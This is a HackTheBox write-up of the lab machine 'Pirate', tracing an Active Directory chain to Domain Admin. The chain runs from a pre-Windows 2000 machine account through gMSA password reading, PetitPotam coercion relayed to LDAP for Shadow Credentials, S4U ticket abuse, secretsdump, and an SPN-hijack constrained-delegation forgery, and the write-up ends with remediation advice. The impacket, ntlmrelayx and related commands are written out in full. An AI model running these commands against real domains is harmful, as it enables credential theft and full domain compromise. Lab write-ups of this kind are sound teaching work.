---
id: "HTB-2026-PIRATE"
title: "HTB Pirate Writeup: Pre-2k to Domain Admin (Hard Windows)"
seoTitle: "HTB Pirate Writeup: Pre-2k to Domain Admin"
seoDescription: "HTB Pirate (pirate.htb) writeup, Hard Windows AD: pre-Windows 2000 machine account, gMSA, LDAP relay and RBCD, then KCD SPN hijack to Domain Admin."
excerpt: "HTB Pirate (pirate.htb) writeup, Hard Windows AD: pre-Windows 2000 machine account, gMSA, LDAP relay and RBCD, then KCD SPN hijack to Domain Admin."
date: "2026-02-28"
updated: "2026-12-08"
retired: "2026-09-05"
tags: ["WRITEUP", "HACKTHEBOX", "WINDOWS", "HARD", "ACTIVE-DIRECTORY", "GMSA", "RBCD", "KCD", "NTLM-RELAY", "SHADOW-CREDENTIALS"]
category: "WRITEUP"
platform: "HACKTHEBOX"
target_os: "WINDOWS"
difficulty: "HARD"
icon: "Terminal"
author: "0x7CC"
published: true
---

## Route through the machine

Pirate is a Hard Windows AD box that strings together five distinct delegation and relay primitives. The chain in the lab notes is **a pre-Windows 2000 machine account (`MS01$`) → read a gMSA password it is allowed to retrieve → pivot into an internal subnet → coerce `WEB01` and relay to LDAP for Shadow Credentials → RBCD/S4U to dump `WEB01` and recover `a.white` → `ForceChangePassword` to `a.white_adm` → a Kerberos constrained-delegation SPN hijack that forges a ticket the DC accepts → SYSTEM on the DC**. Every step is Kerberos or ACL abuse; nothing relies on a memory bug.

`pirate.htb` is the domain, `DC01.pirate.htb` the DC, and `WEB01` (`192.168.100.2`) an internal host. `<LAB_IP>` is the per-session address; passwords, hashes and flags are redacted. The DC clock is ~7 hours ahead, so `faketime` and a matching `krb5.conf` are set up first.

## Recon and the relay opening

```bash
nmap -sCV -p- <LAB_IP> -oA nmap_full
```

The host is a domain controller (DNS, Kerberos, LDAP/S, SMB, WinRM). Validating the supplied `pentest` credentials against SMB and LDAP reveals the pivotal detail: **SMB signing is required, but LDAP signing is not**. Unsigned LDAP is a standing invitation for an NTLM relay later.

## Why a pre-Windows 2000 account is a free foothold

"Pre-Windows 2000 compatible" computer accounts are created with a predictable initial state: the User-Account-Control flags `WORKSTATION_TRUST_ACCOUNT | PASSWD_NOTREQD` (value `4128`), and — by long-standing convention — a password equal to the account's `sAMAccountName` without the trailing `$`, lowercased. If such accounts are never joined/reset, that password still works.

Query LDAP for them:

```bash
# computer objects with userAccountControl=4128
```

Two appear: `MS01$` and `EXCH01$`. Requesting a TGT for `MS01$` with the convention password succeeds:

```bash
impacket-getTGT 'pirate.htb/MS01$:<MS01_PASSWORD>' -dc-ip <LAB_IP>
```

## From machine account to gMSA

### Why `MS01$` can read a service password

Group Managed Service Accounts store their password in AD, readable only by principals listed in `msDS-GroupMSAMembership`/`msDS-AllowedToRetrieveManagedPassword`. `MS01$` holds that right over `gMSA_ADCS_prod$`, so with its TGT we can read the gMSA's managed password blob and derive its NT hash:

```bash
export KRB5CCNAME=MS01.ccache
bloodyAD -d pirate.htb --host DC01.pirate.htb -k get object "gMSA_ADCS_prod$" --attr msDS-ManagedPassword
```

The gMSA hash authenticates to WinRM on the DC (`Pwn3d!`):

```bash
evil-winrm -i <LAB_IP> -u 'gMSA_ADCS_prod$' -H <GMSA_HASH>
```

## Pivot to the internal subnet

`ipconfig /all` shows the DC is dual-homed with a second adapter on `192.168.100.0/24`. Deploy a Ligolo-ng agent from the WinRM session, connect it back to a local proxy, and route the subnet. Scanning finds `WEB01` at `192.168.100.2` — crucially, with **SMB signing disabled**, which makes it a relay/coercion target.

## Coerce WEB01 and relay for Shadow Credentials

### Why coercion + relay yields control

We hold a gMSA account and WEB01 trusts the domain; because LDAP on the DC accepts unsigned binds, an authentication coerced out of WEB01 can be *relayed* to the DC's LDAP service and used to write WEB01's own attributes — specifically `msDS-KeyCredentialLink` (Shadow Credentials), which lets us authenticate as `WEB01$` via a certificate.

Set up `ntlmrelayx` against LDAP (using a Ligolo reverse listener to forward the coerced SMB back to the attacker, since 445/80 are occupied on the DC), then coerce WEB01's WebClient with PetitPotam:

```bash
sudo impacket-ntlmrelayx -t ldap://<LAB_IP> --remove-mic --shadow-credentials --delegate-access -smb2support
python3 PetitPotam.py -u 'gMSA_ADCS_prod$' -p '' -d pirate.htb -hashes ':<GMSA_HASH>' "192.168.100.1@8080/test" 192.168.100.2
```

The relay writes Shadow Credentials for `WEB01$`.

## RBCD / S4U to dump WEB01

With the Shadow Credential key we obtain a `WEB01$` TGT and perform S4U2Self + S4U2Proxy to request a service ticket impersonating Administrator for `cifs/WEB01` — then dump WEB01's secrets:

```bash
impacket-getST -spn 'cifs/WEB01.pirate.htb' -impersonate Administrator -dc-ip <LAB_IP> 'pirate.htb/<SHADOW_CRED>'
export KRB5CCNAME=Administrator@cifs_WEB01.pirate.htb@PIRATE.HTB.ccache
impacket-secretsdump -k -no-pass WEB01.pirate.htb -target-ip 192.168.100.2
```

The dump reveals a cleartext autologon `DefaultPassword` for `a.white`.

## Final ascent: KCD with protocol transition and SPN hijack

Following BloodHound, `a.white` has `ForceChangePassword` over `a.white_adm`; reset it, and note that `a.white_adm` has **WriteSPN** over the DC's own computer object `DC01$`.

### Why hijacking an SPN forges DC access

`a.white` is configured for Kerberos constrained delegation *with protocol transition* to `HTTP/WEB01.pirate.htb`. Protocol transition means it can request a service ticket for *any* user to that SPN. If we move the `HTTP/WEB01.pirate.htb` SPN onto `DC01$` (using WriteSPN), the KDC now believes that service lives on the DC. We then request a ticket for Administrator to it, and rewrite the service class to `cifs/DC01` with `-altservice`. Because the resulting ticket is encrypted with the DC's long-term key, the DC accepts it as valid.

```bash
# remove the SPN from WEB01$ and add it to DC01$ (WriteSPN)
python3 krbrelayx/addspn.py -u 'pirate.htb\a.white_adm' -p '<AWADM_PASSWORD>' -t 'DC01$' -s 'HTTP/WEB01.pirate.htb' <LAB_IP>
# forge the service ticket, rewriting to cifs/DC01
impacket-getST -spn 'HTTP/WEB01.pirate.htb' -impersonate Administrator -dc-ip <LAB_IP> \
  'pirate.htb/a.white_adm:<AWADM_PASSWORD>' -altservice 'cifs/DC01.pirate.htb'
export KRB5CCNAME=Administrator@cifs_DC01.pirate.htb@PIRATE.HTB.ccache
```

That ticket grants SYSTEM on the DC, and the root flag:

```bash
impacket-psexec -k -no-pass DC01.pirate.htb
```

## Remediation and checks

- Reset and properly provision pre-Windows 2000 computer accounts; never leave an account whose password equals its name. Audit for `userAccountControl` containing `PASSWD_NOTREQD`.
- Require LDAP signing and channel binding on domain controllers so coerced authentications cannot be relayed to LDAP.
- Disable the WebClient service where unneeded and segment internal subnets so a compromised DC adapter cannot reach and coerce `WEB01`.
- Restrict who can retrieve gMSA passwords, and avoid storing autologon `DefaultPassword` in the registry.
- Tightly control `WriteSPN` on domain-controller objects and review constrained-delegation configurations with protocol transition — they are powerful impersonation primitives.

## References

- Lab notes: `rstride/htb` `box/windows/hard/pirate/writeup.md`
- [0xdf — HTB: Pirate](https://0xdf.gitlab.io/2026/09/05/htb-pirate.html) (retirement date 05 Sep 2026)
- [SpecterOps — Shadow Credentials (msDS-KeyCredentialLink)](https://posts.specterops.io/shadow-credentials-abusing-key-trust-account-mapping-for-takeover-8ee1a53566ab)
